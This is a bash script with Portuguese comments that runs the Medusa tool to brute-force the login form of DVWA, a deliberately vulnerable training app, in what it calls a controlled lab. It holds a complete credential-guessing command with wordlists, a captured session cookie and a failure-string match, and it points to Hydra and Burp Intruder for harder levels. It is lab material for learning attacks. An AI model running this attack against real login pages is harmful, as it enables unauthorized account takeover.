#!/usr/bin/env bash
# =============================================================
# Força bruta em formulário web (DVWA) com Medusa
# Uso: ./dvwa_web_bruteforce.sh <IP_ALVO> <COOKIE_PHPSESSID>
# Ambiente: laboratório controlado (DVWA em Metasploitable 2)
#
# Pré-requisitos:
#   1) DVWA com Security Level = LOW
#   2) Capturar o cookie PHPSESSID logado (DevTools > Application
#      ou Burp Suite) e o parâmetro de login da página.
# =============================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"
COOKIE="${2:-PHPSESSID=COLE_SEU_COOKIE_AQUI; security=low}"
USERS="../wordlists/users.txt"
PASS="../wordlists/passwords.txt"

echo "[*] Alvo: http://$ALVO/dvwa/vulnerabilities/brute/"
echo

# Módulo HTTP do Medusa com formulário GET.
# FORM-DATA: parâmetros username / password + marcador de falha "Username and/or password incorrect"
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M http -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m FORM-DATA:"GET" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m COOKIE:"$COOKIE" \
  -t 4 -f

echo
echo "[*] Observação: em níveis de segurança maiores do DVWA (medium/high)"
echo "    há tokens CSRF e delays — Medusa sozinho não resolve, use Hydra ou Burp Intruder."
